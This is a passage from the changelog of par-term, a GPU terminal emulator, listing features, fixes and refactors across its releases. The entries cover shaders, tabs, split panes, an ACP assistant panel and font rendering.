- Updated `CONTRIBUTING.md`, `docs/CONCURRENCY.md`, `docs/STATE_LIFECYCLE.md`, `docs/ARCHITECTURE.md` with deep technical overviews.
- Simplified `README.md` with a quick start guide.
- Added per-module documentation for re-exports, locking rules, and architectural patterns; documented 3-tier shader resolution chain and legacy `Tab` field migration plans.

---

## [0.24.0] - 2026-02-27

### Fixed
- **Box-Drawing Line Thickness**: Snapped box-drawing pixel rectangles to integer boundaries for consistent line thickness.
- **Prettifier Improvements**: Fixed source-to-rendered line mapping, synced cell dimensions for inline graphics, and implemented Claude Code integration enhancements.
- **Security & Reliability**: Sanitized paste control characters, restricted MCP IPC file permissions, and redacted passwords from session logs.
- **System**: Implemented graceful shutdown sequence and restricted config variable substitution to an allowlist.

### Changed
- **Internal Architecture**: Decomposed `window_state.rs` into focused sub-modules and extracted render coordination functions.

---

## [0.23.0] - 2026-02-25

### Added
- **Content Prettifier**: New system to detect and render structured content (Markdown, JSON, etc.) with syntax highlighting and format-specific enhancements.

### Changed
- **Font Hinting**: Enabled by default for improved text sharpness.
- **Dependencies**: Updated workspace dependencies to latest versions.

### Fixed
- **Settings Search**: Fixed and updated search keywords across all settings tabs.
- **Split Pane Mode**: Fixed inline graphics, scrollback, and scrollbar rendering in split-pane layouts.
- **Window Arrangements**: Resolved DPI-related positioning and sizing issues on multi-monitor setups.
- **Rendering**: Fixed character artifacts in glyph atlas and improved symbol rendering from emoji fonts.
- **Usability**: Improved text selection in mouse-tracking apps and fixed trackpad micro-selection jitter.

---
## [0.22.0] - 2026-02-22

### Added
- **Assistant Panel**: Added code block rendering, message queueing/cancellation, and multi-line chat input.
- **ACP Integration**: Support for custom ACP agents (including Ollama) and better context restoration across reconnects.
- **Debugging**: New `par-term-acp-harness` for reproducing Assistant Panel sessions and `terminal_screenshot` MCP tool.
- **Aesthetics**: New `glass-sphere-bounce.glsl` shader and sharpened tab bar borders.

### Changed
- **Dependencies**: Updated `par-term-emu-core-rust` and rebranded Claude ACP bridge package.
- **Security**: Split screenshot permissions from YOLO mode.

### Fixed
- **Performance**: Resolved input and shader lag by refining idle-throttling logic.
- **ACP Handshaking**: Fixed connection failures in app bundles and nested session blocking.
- **UI/UX**: Resolved chat input visibility issues, UTF-8 command truncation panics, and Escape key behavior.

---
## [0.21.0] - 2026-02-20

### Added
- **Customization**: Replaced emoji presets with ~120 Nerd Font icons and added support for per-tab custom icons and manual renaming.
- **Tab Behavior**: New `tab_title_mode` for finer control over automatic title updates.

### Changed
- **Power Efficiency**: Major reduction in idle CPU usage (~103% to ~18-25%) via adaptive polling and conditional dirty tracking.
- **UI Responsiveness**: Decoupled idle wakeup cadence from FPS and throttled inactive tab refresh.

### Fixed
- **Multi-Window Layouts**: Fixed tab property restoration for arrangements with multiple windows.
- **Responsiveness**: Resolved input lag during heavy output by switching to `try_lock()` in the render path.
- **Rendering**: Fixed tab bar corner thickness, scrollbar overlap, and vertically squashed Unicode symbols.

---
## [0.20.0] - 2026-02-20

### Added
- **Updates**: Hourly update check frequency and a new clickable status bar widget for available updates.
- **UI/UX**: Dropdown new-tab menu, real-time pane background previews, and a file transfer progress overlay.
- **Shaders**: New `rain-glass.glsl` background shader and an outline-only mode for inactive tabs.

### Changed
- **Defaults**: Disabled window padding by default and set `tab_bar_mode` to `always`.

### Fixed
- **File Transfers**: Fixed uploads hanging over SSH and implemented background threads for PTY writes.
- **Split Panes**: Corrected mouse event routing and divider resize logic in split-pane mode.
- **Rendering**: Resolved inline image display issues for large files and fixed live window padding updates.

---
## [0.19.0] - 2026-02-19

### Added
- **Link Highlighting**: Configurable link highlight colors, underlining support, and stipple underline style.
- **Settings**: Auto-focus for settings search input.

### Fixed
- **Shutdown**: Implemented fast window shutdown by moving I/O to background threads.
- **Symbols**: Fixed media control character rendering as colored emoji.
- **Distribution**: Reduced crate package size by excluding non-essential files.

---
## [0.18.0] - 2026-02-18

### Added
- **Quick Settings**: Added BG and Cursor Shader toggles to the quick settings strip.
- **Focus Tracking**: Forward CSI focus-in/out sequences to PTYs for applications like tmux.

### Fixed
- **Rendering**: Fixed dingbat/symbol characters rendering as colored emoji instead of monochrome.
- **Input**: Suppressed focus clicks to prevent accidental clipboard loss in mouse-aware apps.
- **Shell Detection**: Improved shell detection with multi-strategy fallback.
- **Settings**: Fixed empty icons in the settings sidebar and resolved version display issues.

### Refactored
- Collapsed `src/config/` re-export layer (~4,800 lines of duplicates removed).
- Extracted SSH, keybinding, scripting, update, input, MCP, and tmux subsystems into dedicated workspace crates.

---
## [0.17.1] - 2026-02-18

### Changed
- Updated workspace dependencies including `zip`, `mdns-sd`, and `ureq`.

### Fixed
- **macOS**: Resolved self-update quarantine issues by stripping Gatekeeper attributes.
- **CI**: Fixed workspace subcrate publishing order.

---
## [0.17.0] - 2026-02-17

### Added
- **Assistant Panel**: DevTools-style panel for terminal inspection and ACP agent integration.
- **Shader Assistant**: Context-triggered shader expertise for agents.
- **File Transfers**: Native UI for iTerm2 OSC 1337 transfers.
- **Per-Pane Backgrounds**: Independent background images for each split pane.
- **Scripting**: New Python-based scripting manager for reacting to terminal events.
- **Team Features**: Dynamic profile loading from remote URLs.
- **Aesthetics**: Auto dark mode and automatic tab styling based on system theme.

### Changed
- Refactored core modules (fonts, terminal, settings, rendering) into dedicated workspace crates.
- Renamed "AI Inspector" to "Assistant".

### Fixed
- Resolved Shift+Tab interception issues.
- Implemented instant window shutdown on macOS.

---
## [0.16.0] - 2026-02-13

### Added
- **Status Bar**: Configurable bar with widgets for system monitoring and session info.
- **Remote Integration**: Support for installing shell integration via SSH.
- **Native Menus**: Platform-appropriate settings access from application menus.
- **SSH Host Management**: Integrated SSH config parsing and Quick Connect dialog.
- **Profile Improvements**: Profile selection on new-tab button and per-profile shell overrides.

---
## [0.15.0] - 2026-02-12

### Added
- **Auto-Switching**: Automatically switch profiles based on current working directory patterns.
- **UI/UX**: Nerd Font icon picker for profiles and support for tab style variants.
- **Audio**: Configurable alert sounds for terminal events.
- **History**: Fuzzy search overlay for command history.
- **Session Management**: Session undo (reopen closed tabs) and automatic session restoration on startup.
- **Layout**: Support for bottom and left tab bar positions.

### Improved
- Moved profile management directly into the Settings window.

### Fixed
- Resolved HiDPI/DPI scaling issues across all UI components.
- Fixed keyboard shortcut routing in egui overlays.

---
## [0.14.0] - 2026-02-11

### Added
- **Self-Update**: In-place update system detecting installation method (Homebrew, cargo, bundle, etc.).
- **Command Separators**: Optional horizontal lines between shell commands using OSC 133 marks.
- **Config Variables**: Environment variable substitution in `config.yaml` using `${VAR}` syntax.
- **Tab Reordering**: Drag-and-drop support for reordering tabs in the tab bar.
- **Window Arrangements**: Save and restore named window layouts with monitor-aware positioning.
- **Settings Persistence**: Persistent expand/collapse states for settings window sections.

### Changed
- Increased default `font_size` to 12.0.

### Fixed
- Improved update notifications and resolved duplicate arrangement name issues.

---
## [0.13.0] - 2026-02-10

### Added
- **Copy Mode**: Keyboard-driven text selection and navigation (Vi-style).
- **Unicode Normalization**: Support for NFC (default), NFD, NFKC, and NFKD forms.
- **Snippets & Actions**: Completed custom variables UI, key sequence simulation, and import/export.

### Fixed
- Resolved emoji rendering issues, tmux pane resize via mouse drag, and link highlighting offsets.

---
## [0.12.0] - 2026-02-10

### Added
- **Snippets & Actions**: New system for text automation and custom macros.
- **Progress Bars**: Thin overlay bars supporting OSC 9;4 and OSC 934 protocols.
- **Paste Improvements**: Configurable paste delay and new newline-control transformations.
- **Pane Enhancements**: GPU-rendered title bars and customizable divider styles.
- **Integration**: OSC 1337 RemoteHost support and current command display in window title.

### Changed
- Major cross-platform keybinding overhaul and modernized terminfo.

### Fixed
- Resolved pane focus indicator settings, background opacity issues, and Linux Ctrl+C behavior.

---
## [0.11.0] - 2026-02-06

### Added
- **Automation**: New "Automation" settings tab for managing regex triggers and coprocesses.
- **Triggers**: Match terminal output to fire actions (highlight, notify, play sound, send text, etc.).
- **Coprocesses**: Background processes that receive terminal output with restart policies.
- **Accessibility**: WCAG-based minimum contrast enforcement.
- **Semantic History**: Ctrl+click (Cmd+click) on file paths to open them in a configured editor.
- **Logging**: Configurable runtime log level control.

### Changed
- Unified logging bridge and improved coprocess PATH resolution.

### Fixed
- Resolved trigger mark deduplication and improved scrollbar command text capture.

---
## [0.10.0] - 2026-02-04

### Added
- **Confirm Close**: Confirmation dialog when closing tabs/panes with active jobs.
- **Exit Action**: Configurable behavior when a shell process exits (close, keep, restart).
- **Modifier Remapping**: Independent remapping for left/right Ctrl, Alt, and Super keys.
- **Physical Keys**: Option to match keybindings by physical position (scan code).
- **Keyboard Protocols**: Support for XTerm `modifyOtherKeys` extension.
- **Performance**: iTerm2-style flicker reduction and manual "Maximize Throughput" mode.
- **Customization**: GPU power preference and per-profile badge configuration.

### Fixed
- Resolved arrow key issues in `less` and other pagers using DECCKM mode.

---
## [0.9.0] - 2026-02-04

### Added
- **Profiles Tab**: New tab in Settings for profile management and drawer visibility toggle.
- **tmux Formatting**: Customizable tmux status bar content via format strings.
- **Welcome Dialog**: Added a link to the changelog in the onboarding popup.

### Fixed
- Resolved segfaults on exit, Windows ARM64 build failures, and HTTPS request panics.
- Improved Windows taskbar icon handling and file watching.

---
## [0.8.0] - 2026-02-03

### Added
- **Startup Directory**: Control over initial working directory (home, previous, or custom).
- **Badge System**: Semi-transparent text overlays with dynamic session variables.
- **Tab Enhancements**: Support for tab stretching and HTML markup in titles.
- **UI/UX**: Tooltips for scrollbar marks and "Reset to Defaults" button in Settings.

### Changed
- Updated core library and enabled tab stretching by default.

### Fixed
- Resolved Windows console window visibility and bash shell integration exit codes.

---
## [0.7.0] - 2026-02-02

### Added
- **Integrations**: Unified installation system for shell integration and shader bundles.
- **Settings**: Added missing UI controls for various configuration options.
- **tmux**: Native status bar display and improved multi-client sync in control mode.
- **Session Logging**: Automatic recording of terminal output in text, HTML, or asciicast formats.
- **Profile System**: Full CRUD for named profiles with a collapsible drawer.
- **Window Management**: New window types (fullscreen, edge-anchored) and target monitor selection.
- **Unicode**: Configurable Unicode version and ambiguous width settings.
- **Paste Special**: Command palette for transforming clipboard content before pasting.
- **Notifications**: Desktop alerts for session exit, activity, and silence.
- **Mouse**: Advanced mouse features including Option+Click cursor movement and focus-follows-mouse.
- **Selection**: Smart selection rules and auto-quoting for dropped files.
- **Search**: Incremental search through scrollback buffer with match highlighting.
- **Font**: Rendering options for anti-aliasing, hinting, and thin strokes.

### Fixed
- Resolved tmux pane display issues, Shift+Enter behavior, and multi-window focus routing.
- Improved DPI scaling across all UI components and fixed various rendering overlaps.

---
## [0.6.0] - 2026-01-29

### Added

- **Shader Gallery**: Visual gallery with screenshots of all 49+ included shaders
  - Hosted on GitHub Pages at https://paulrobello.github.io/par-term/
  - Auto-deploys on changes to gh-pages folder
- **CLI Options**: New command-line flags for automation and scripting
  - `--screenshot <path>`: Take screenshot and save to file
  - `--shader <name>`: Override background shader
  - `--exit-after <seconds>`: Exit after specified duration
  - `--command <cmd>`: Run command instead of default shell
- **Configurable Keybindings**: Customize all keyboard shortcuts
  - Edit `~/.config/par-term/keybindings.yaml`
  - Support for modifier keys (Ctrl, Alt, Shift, Super)
- **Shader Distribution System**: Easy shader installation
  - `par-term install-shaders` CLI command
  - Downloads shaders from latest GitHub release
  - Options: `-y` (no prompt), `--force` (overwrite existing)

### Fixed

- **Option+Click Cursor Movement**: Use arrow key sequences instead of absolute cursor positioning
  - Shells interpret arrow keys correctly for cursor movement within command line
  - Queries terminal's actual cursor position to calculate movement delta
- **Option+Click Selection Conflict**: Prevent text selection when Option+click moves cursor
  - Button press state now set after special click handlers return
  - Rectangular selection changed to Option+Cmd (matching iTerm2)
- **Custom Shader Background Handling**: Preserve solid color background when custom shader is disabled
- **Full Content Mode Compositing**: Shader output used directly without re-compositing terminal content on top

### Documentation

- Synced COMPOSITOR.md and CUSTOM_SHADERS.md with current implementation
- Updated README with CLI shader installer instructions

---

## [0.5.0] - 2026-01-29

### Added

#### Settings & Configuration
- **Standalone Settings Window**: Moved settings UI from overlay to dedicated window
  - `F12` or `Cmd+,` (macOS) / `Ctrl+,` (Linux/Windows) to open
  - Automatically brought to front when terminal gains focus
  - View and edit settings while terminal content remains visible
- **Per-Shader Configuration System**: 3-tier configuration for background and cursor shaders
  - Shader metadata defaults embedded in GLSL files (`/*! par-term shader metadata ... */`)
  - Per-shader user overrides in `shader_configs` section of config.yaml
  - Global config fallback for unspecified values
  - "Save Defaults to Shader" button to write settings back to shader files
  - Per-shader UI controls for animation_speed, brightness, text_opacity, texture channels
- **Shader Hot Reload**: Automatic shader reloading when files are modified on disk
  - Configurable via `shader_hot_reload` (default: false) and `shader_hot_reload_delay` (default: 100ms)
  - Desktop notifications on reload success/failure
  - Visual bell on compilation errors when enabled
- **Power Saving Options**: Reduce resource usage when window is unfocused
  - `pause_shaders_on_blur` (default: true): Pause shader animations when unfocused
  - `pause_refresh_on_blur` (default: false): Reduce refresh rate when unfocused
  - `unfocused_fps` (default: 30): Target FPS when window is unfocused
- **Cursor Lock Options**: Prevent applications from overriding cursor preferences
  - `lock_cursor_visibility`: Prevent apps from hiding cursor via DECTCEM
  - `lock_cursor_style`: Prevent apps from changing cursor style via DECSCUSR
  - `lock_cursor_blink`: Prevent apps from enabling cursor blink when user has it disabled
- **Background Mode Options**: Choose between theme default, solid color, or background image
  - `background_mode`: "default", "color", or "image"
  - `background_color`: Custom solid color with color picker in UI
  - Solid color passed to shaders via `iBackgroundColor` uniform
- **Resize Overlay**: Centered overlay during window resize showing dimensions
  - Displays both character (cols×rows) and pixel dimensions
  - Auto-hides 1 second after resize stops
- **Grid-Based Window Sizing**: Calculate initial window size from cols×rows
  - No visible resize on startup (like iTerm2)
  - "Use Current Size" button in settings to save current dimensions

#### Terminal Features
- **Bracketed Paste Mode Support**: Proper paste handling for shells that support it
  - Wraps pasted content with `ESC[200~`/`ESC[201~` sequences
  - Prevents accidental command execution when pasting text with newlines
  - Works with bash 4.4+, zsh, fish, and other modern shells
- **DECSCUSR Cursor Shape Support**: Dynamic cursor changes via escape sequences
  - Applications can change cursor style (block/underline/bar) and blink state
  - Respects user's `lock_cursor_style` and `lock_cursor_blink` settings
- **Multi-Character Grapheme Cluster Rendering**: Proper handling of complex Unicode
  - Flag emoji (🇺🇸) using regional indicator pairs
  - ZWJ sequences (👨‍👩‍👧‍👦) for family/profession emoji
  - Skin tone modifiers (👋🏽)
  - Combining characters (diacritics)
  - Requires par-term-emu-core-rust v0.22.0
- **Box Drawing Geometric Rendering**: Pixel-perfect TUI borders and block characters
  - Light/heavy horizontal and vertical lines (─ ━ │ ┃)
  - All corners, T-junctions, and crosses (┌ ┐ └ ┘ ├ ┤ ┬ ┴ ┼ etc.)
  - Double lines and corners (═ ║ ╔ ╗ ╚ ╝ etc.)
  - Rounded corners (╭ ╮ ╯ ╰)
  - Solid, partial, and quadrant block elements (█ ▄ ▀ ▐ ▌ etc.)
  - Eliminates gaps between adjacent cells

#### Tab Bar Enhancements
- **Tab Bar Color Configuration**: 11 new options for full color customization
  - Background, active/inactive/hover tab colors
  - Text colors, indicator colors, close button colors
  - Settings UI panel for live color editing
- **Per-Tab Custom Colors**: Right-click context menu to set individual tab colors
  - Color presets row with custom color picker
  - Color indicator dot on inactive tabs with custom colors
- **Tab Layout Improvements**:
  - Equal-width tabs that spread across available space
  - Horizontal scrolling with arrow buttons when tabs exceed minimum width
  - Configurable `tab_min_width` (default: 120px, range: 120-512px)
  - Tab borders with configurable width and color
  - Toggle for tab close button visibility
- **Inactive Tab Dimming**: Visual distinction for active tab
  - `dim_inactive_tabs` (default: true)
  - `inactive_tab_opacity` (default: 0.6)

#### Shader System
- **Cubemap Support**: Load 6-face cubemap textures for environment reflections
  - Auto-discovery of cubemap folders in settings UI dropdown
  - Standard naming convention: px/nx/py/ny/pz/nz
- **iTimeKeyPress Uniform**: Track when last key was pressed for typing effects
  - Enables screen pulses, typing animations, keystroke visualizations
  - Included keypress_pulse.glsl demo shader
- **use_background_as_channel0**: Option to use app's background image as iChannel0
  - Allows shaders to incorporate configured background image into effects
- **New Background Shaders**:
  - `rain.glsl`: Rain on glass post-processing effect
  - `singularity.glsl`: Whirling blackhole with red/blue accretion disk
  - `universe-within.glsl`: Mystical neural network with pulsing nodes
  - `convergence.glsl`: Swirling voronoi patterns with lightning bolt
  - `gyroid.glsl`: Raymarched gyroid tunnel with colorful lighting
  - `dodecagon-pattern.glsl`: BRDF metallic tile pattern
  - `arcane-portal.glsl`: Animated portal with swirling energy
  - `bumped_sinusoidal_warp.glsl`: Warped texture effect
- **Cursor Shader Overrides**: Per-shader settings for cursor effects
  - animation_speed, hides_cursor, disable_in_alt_screen

#### Window Transparency
- **Proper Window Transparency Support**: Correct alpha handling across platforms
  - Appropriate alpha mode selection based on surface capabilities
  - macOS window blur support via CGS private API
  - `transparency_affects_only_default_background` (default: true)
  - `keep_text_opaque` option to maintain text clarity
  - RLE background rendering to eliminate seams between cells

#### macOS Improvements
- **macOS Clipboard Shortcuts**: `Cmd+C` and `Cmd+V` support
- **Keyboard Shortcuts in Shader Editors**: Fixed `Cmd+A/C/V/X` in text editors

### Changed
- **Core Library Update**: Bumped `par-term-emu-core-rust` to v0.22.0 for grapheme cluster support
- **Default VSync Mode**: Changed to FIFO (most compatible across platforms)
- **Default Unfocused FPS**: Changed from 10 to 30 for better background responsiveness
- **Default Blur Radius**: Changed to 8 for better visual effect
- **Build Target**: `make build` now uses release mode; added `make build-debug` for debug builds
- **Shader Optimizations**:
  - Removed iChannel4 terminal blending dependencies from background shaders
  - Replaced pow(x, n) with multiplications
  - Precomputed constants and reduced loop iterations

### Fixed
- **Text Clarity with Shaders**: Use nearest filtering instead of linear for terminal texture
- **Shader Transparency Chaining**: Preserve transparency when both background and cursor shaders enabled
- **Double Opacity Bug**: Fixed background getting darker when cursor shader enabled with opacity < 100%
- **DPI Scaling**: Properly recalculate font metrics when moving between displays with different DPIs
- **Background Image Loading**: Fixed tilde expansion and uniform buffer layout
- **Cursor Settings**: Cursor style and blink changes now apply to running terminals
- **FPS Throttling**: Properly throttle when window unfocused with pause_refresh_on_blur
- **Selection Bug**: Modifier keys (Ctrl/Alt/Cmd) alone no longer clear text selection
- **Tab Bar Click-Through**: Tab close button clicks no longer leak to terminal
- **Alt Screen Rendering**: Fixed black screen when cursor shader disabled for alt screen apps
- **Animation Resume**: Respect user's animation settings when resuming from blur
- **Box Drawing Lines**: Adjusted thickness for cell aspect ratio consistency

### Refactored
- **Large File Extraction**: Decomposed monolithic files into focused modules
  - `config/` module directory with types.rs, defaults.rs
  - `font_manager/` with types.rs, loader.rs, fallbacks.rs
  - `settings_ui/` with shader_editor.rs, cursor_shader_editor.rs, shader_dialogs.rs
  - `custom_shader_renderer/` with pipeline.rs, cursor.rs
  - `cell_renderer/` with pipeline.rs
  - `window_state/` with tab_ops.rs, scroll_ops.rs, keyboard_handlers.rs
  - `mouse_events/` with text_selection.rs, url_hover.rs
  - `app/handler/` with notifications.rs
- **DRY Helpers**: RendererInitParams, ConfigChanges structs for cleaner code
- **GPU Utilities**: New gpu_utils.rs module with reusable sampler and texture helpers

### Documentation
- Added `docs/SHADERS.md` with complete list of 49 included shaders by category
- Updated `docs/CUSTOM_SHADERS.md` with all uniforms and configuration options
- Added code organization guidelines to CLAUDE.md

---

## [0.4.0] - 2026-01-23

### Added
- **Multi-Tab Support**: Multiple terminal tabs per window with independent PTY sessions
  - `Cmd/Ctrl+T` to create a new tab
  - `Cmd/Ctrl+W` to close tab (or window if single tab)
  - `Cmd/Ctrl+Shift+[/]` or `Ctrl+Tab/Shift+Tab` to switch tabs
  - `Cmd/Ctrl+1-9` for direct tab access
  - `Cmd/Ctrl+Shift+Left/Right` to reorder tabs
  - Tab duplication with inherited working directory
  - Visual tab bar with close buttons, activity indicators, and bell icons
  - Configurable tab bar visibility (always, when_multiple, never)
- **Multi-Window Support**: Spawn multiple independent terminal windows
  - `Cmd/Ctrl+N` to open a new terminal window
  - Each window runs its own shell process with separate scrollback and state
  - Application exits when the last window is closed
- **Native Menu Bar**: Cross-platform native menu support using the `muda` crate
  - macOS: Global application menu bar with standard macOS conventions
  - Windows/Linux: Per-window menu bar with GTK integration on Linux
  - Full keyboard accelerators for all menu items
  - Menu structure: File, Edit, View, Tab, Window (macOS), Help
- **Shader Texture Channels**: Shadertoy-compatible iChannel1-4 texture support
  - Load custom textures for use in GLSL shaders
  - Configure via `custom_shader_channel1` through `custom_shader_channel4` settings
  - Supports PNG, JPEG, and other common image formats
- **Shader Brightness Control**: New `custom_shader_brightness` setting
  - Dims shader background to improve text readability (0.05 = very dark, 1.0 = full)
- **Cursor Shader Improvements**: Enhanced cursor shader system
  - New `cursor_shader_hides_cursor` option to fully replace cursor rendering
  - Allows cursor shaders to completely control cursor appearance
- **Custom Shaders Collection**: 40+ included GLSL shaders in `shaders/` directory
  - Background effects: starfield, galaxy, underwater, CRT, bloom, clouds, happy_fractal, bumped_sinusoidal_warp
  - Cursor effects: glow, sweep, trail, warp, blaze, ripple, pacman, orbit

### Changed
- **Architecture Refactor**: Decomposed monolithic `AppState` into modular components
  - `TabManager`: Coordinates multiple tabs within each window
  - `WindowManager`: Coordinates multiple windows and handles menu events
  - `WindowState`: Per-window state (terminal, renderer, input, UI)
  - Event routing by `WindowId` and tab index for proper multi-window/tab support

### Documentation
- Added `docs/CUSTOM_SHADERS.md` - Comprehensive guide for installing and creating shaders
- Updated `docs/ARCHITECTURE.md` - Added TabManager and texture system details
- Updated README with multi-tab keyboard shortcuts and configuration

---

## [0.3.0] - 2026-01-21

### Added
- **Ghostty-Compatible Cursor Shaders**: Full support for cursor-based shader animations
  - `iCurrentCursor`, `iPreviousCursor` uniforms for cursor position and size
  - `iCurrentCursorColor` uniform for cursor color
  - `iTimeCursorChange` uniform for cursor movement timing
  - Built-in cursor shaders: sweep, warp, glow, blaze, trail, ripple, boom
- **Configurable Cursor Color**: New cursor color setting exposed to shaders
- **Cursor Style Toggle**: `Cmd+,` (macOS) / `Ctrl+,` to cycle through Block, Beam, and Underline styles
- **Geometric Cursor Rendering**: Proper visual rendering for all cursor styles

### Fixed
- **Login Shell Support**: Fixed issues with login shell initialization and environment loading

### Changed
- **Shader Editor Improvements**: Background and cursor shader editors now show filename in window header

---

## [0.2.0] - 2026-01-20

### Added
- **Intelligent Redraw Loop (Power Efficiency)**: Significantly reduced CPU/GPU usage by switching from continuous polling to event-driven rendering
  - Switched from `ControlFlow::Poll` to `ControlFlow::Wait`
  - Implemented smart wake-up logic for cursor blinking, smooth scrolling, and custom shader animations
  - Redraws are now requested only when content actually changes or animations are active
- **parking_lot Mutex Migration**: Migrated from `std::sync::Mutex` to `parking_lot::Mutex` for improved performance and robustness
  - Eliminated Mutex poisoning risk, preventing crash loops if a thread panics while holding a lock

### Fixed
- **Dropped User Input**: Fixed a critical logic error where key presses, paste operations, and middle-click paste could be silently discarded if the terminal lock was contested (e.g., during rendering). Replaced `try_lock()` with `.lock().await` for all critical input paths.
- **Audio Bell Panic**: Fixed a crash on startup on systems without audio devices. `AudioBell` now fails gracefully and returns a disabled state instead of panicking.

### Changed
- **Core Library Update**: Bumped `par-term-emu-core-rust` to v0.21.0 to leverage safe environment variable APIs and non-poisoning mutexes.

## [0.1.0] - 2025-11-24

### Fixed - Critical (2025-11-24)
- **macOS crash on startup (NSInvalidArgumentException)**: Fixed crash when calling `setDisplaySyncEnabled:` on wrong layer type
  - Added proper type checking using `objc2::runtime::AnyClass::name()` to verify layer is `CAMetalLayer`
  - Fixed class name retrieval to correctly detect layer type
  - Moved Metal layer configuration to AFTER renderer/surface creation (src/app.rs:264-270)
  - Application now starts successfully without crashing
  - Root cause: Was trying to call Metal-specific methods before wgpu created the Metal surface
  - Files: `src/macos_metal.rs:48-75`, `src/app.rs:264-270`

### Added - Configuration (2025-11-24)
- **max_fps configuration option** - Control target frame rate (matches WezTerm's naming)
  - Renamed `refresh_rate` to `max_fps` for clarity (backward compatible via alias)
  - Default: 60 FPS
  - Controls how frequently terminal requests screen redraws
  - Documentation includes macOS VSync throttling caveat
  - Files: `src/config.rs:98-104`, `src/app.rs:334`, `examples/config-complete.yaml:165-170`

### Known Limitations - Performance (2025-11-24)
- **macOS FPS throttling remains at ~22-25 FPS** despite CAMetalLayer configuration
  - Successfully configures `displaySyncEnabled = false` on CAMetalLayer
  - Verified setting is applied (logs confirm `displaySyncEnabled = false`)
  - However, FPS remains throttled at ~22-25 FPS with 40-53ms frame times
  - Root cause: Issue appears to be in wgpu's rendering pipeline, not just CAMetalLayer settings
  - wgpu may have additional VSync or frame pacing logic that can't be disabled via CAMetalLayer alone
  - Alternative approaches (WezTerm's native Cocoa, iTerm2's CVDisplayLink) bypass wgpu entirely
  - **Status**: Functional but FPS-limited. May require wgpu upstream changes or alternative rendering approach
  - Files: `src/macos_metal.rs` (new), `src/app.rs:264-270`, `src/cell_renderer.rs:107`, `src/lib.rs:13`, `src/main.rs:11`
  - Dependencies: Added `objc2`, `objc2-app-kit`, `objc2-foundation`, `objc2-quartz-core`, `raw-window-handle` for macOS
  - **Note added 2026-11-24:** the files and stack this entry describes predate the current wgpu 30-based renderer and no longer exist in the tree. Whether the ~22-25 FPS cap still applies on the current stack has **not** been re-measured; see "Known performance limits" in `docs/guides/TROUBLESHOOTING.md` and its baseline table before assuming the cap is still current.

### Planned Features
- Clipboard history integration (pending core library API)
- Tmux control protocol support
- Color accessibility controls (contrast, brightness)
- Dynamic font hot-reloading
- Font subsetting for large CJK fonts
- Split pane support (horizontal/vertical)

---

## [0.2.1] - 2025-11-23 - Emoji Sequence Preservation

### Changed - Core Library Compatibility
- **Updated to par-term-emu-core-rust v0.10.0**
  - Cell struct now uses `grapheme: String` instead of `character: char` for full emoji sequence preservation
  - Supports variation selectors (⚠️ vs ⚠), skin tone modifiers (👋🏽), ZWJ sequences (👨‍👩‍👧‍👦), regional indicators (🇺🇸)
  - Cell no longer implements `Copy` trait, now `Clone` only (breaking change in rendering code)
  - Text shaping now receives complete grapheme clusters for proper emoji rendering
  - All character operations updated to extract base character from grapheme when needed
  - Changed from `copy_from_slice` to `clone_from_slice` for cell array operations

### Fixed - Emoji Rendering
- **Emoji sequences are now preserved** during text shaping instead of being broken into individual characters
- **Variation selector font selection**: Emoji with FE0F variation selector now force emoji font selection (fixes ⚠️ ❤️ rendering in color)
- **Texture filtering artifacts**: Changed from linear to nearest filtering to eliminate edge artifacts and bleeding between glyphs
- **Flag placeholder boxes**: Regional indicators no longer cache fallback boxes, only rendered via text shaping
- **Flag scaling**: Removed 1.5x scaling for flags, now same size as other emoji for visual consistency
- **Emoji modifier caching**: Variation selectors, skin tone modifiers, ZWJ, and regional indicators now skip individual glyph caching

---

## [0.2.0] - 2025-11-23 - Font Features & Hyperlinks

### Added - Font Features

#### Multiple Font Families
- **Styled font support**: Configure separate fonts for bold, italic, and bold-italic text
  - `font_family_bold`: Use professionally designed bold fonts instead of synthetic bold
  - `font_family_italic`: Use proper italic/oblique fonts
  - `font_family_bold_italic`: Use dedicated bold-italic variants
  - Smart fallback to primary font if styled fonts not configured
  - Font indexing system: 0=primary, 1=bold, 2=italic, 3=bold-italic, 4+=range fonts

#### Custom Font Ranges
- **Unicode range mapping**: Map specific fonts to Unicode character ranges
  - Configure fonts for specific codepoint ranges (e.g., 0x4E00-0x9FFF for CJK)
  - Perfect for CJK scripts (Chinese, Japanese, Korean)
  - Custom emoji fonts (Apple Color Emoji, Noto Color Emoji)
  - Mathematical symbols with specialized math fonts
  - Box drawing characters with monospace fonts
  - Font priority system: styled fonts → range fonts → fallback fonts → primary font
  - `FontRange` config structure with start/end codepoints

#### Optimized Glyph Caching
- **Compound cache keys**: Separate cache entries for each style combination
  - `GlyphCacheKey(character, bold, italic)` enables proper styled font rendering
  - Changed from `HashMap<char, GlyphInfo>` to `HashMap<GlyphCacheKey, GlyphInfo>`
  - Maintains O(1) lookup performance
  - Supports thousands of unique glyph combinations efficiently

### Added - Hyperlink Features

#### OSC 8 Hyperlink Support
- **Full OSC 8 protocol support**: Terminal hyperlinks work alongside regex detection
  - Added `hyperlink_id: Option<u32>` field to `Cell` struct
  - Cell conversion extracts `hyperlink_id` from terminal cell flags
  - `get_all_hyperlinks()`: Returns all hyperlinks from terminal
  - `get_hyperlink_url(id)`: Returns URL for specific hyperlink ID
  - `detect_osc8_hyperlinks()`: Extracts OSC 8 hyperlinks from cells
  - Combined detection: OSC 8 hyperlinks + regex URLs rendered together

### Added - Documentation

#### User Documentation
- **QUICK_START_FONTS.md**: 5-minute setup guide with step-by-step instructions
- **examples/README.md**: Comprehensive guide with Unicode reference table
- **examples/config-styled-fonts.yaml**: Bold/italic font configuration example
- **examples/config-font-ranges.yaml**: Unicode range mapping examples
- **examples/config-complete.yaml**: Complete feature showcase
- **test_fonts.sh**: Comprehensive test script with 12 test cases

#### Technical Documentation
- **IMPLEMENTATION_SUMMARY.md**: Complete technical reference
- **RELEASE_CHECKLIST.md**: Production readiness verification

### Changed

#### Core Structures
- **Cell struct**: Added `hyperlink_id: Option<u32>` field
- **FontManager**: Extended to manage styled fonts and range-specific fonts
- **GlyphCacheKey**: New compound key type for cache lookups
- **Config struct**: Added font configuration fields

#### Rendering Pipeline
- **CellRenderer**: Updated to use compound glyph cache keys
- **URL Detection**: Enhanced to combine OSC 8 and regex detection
- **Terminal Integration**: Added hyperlink accessor methods

### Fixed
- **Clippy warnings**: Fixed collapsible if statement
- **Formatting**: All code formatted with rustfmt
- **Font traits**: Added Clone/Debug implementations for FontData

### Performance
- Maintains O(1) glyph cache lookups
- Fonts loaded once, Arc-shared across glyphs
- Negligible overhead for range checks

### Testing
- All 33 tests pass (6 PTY tests ignored as expected)
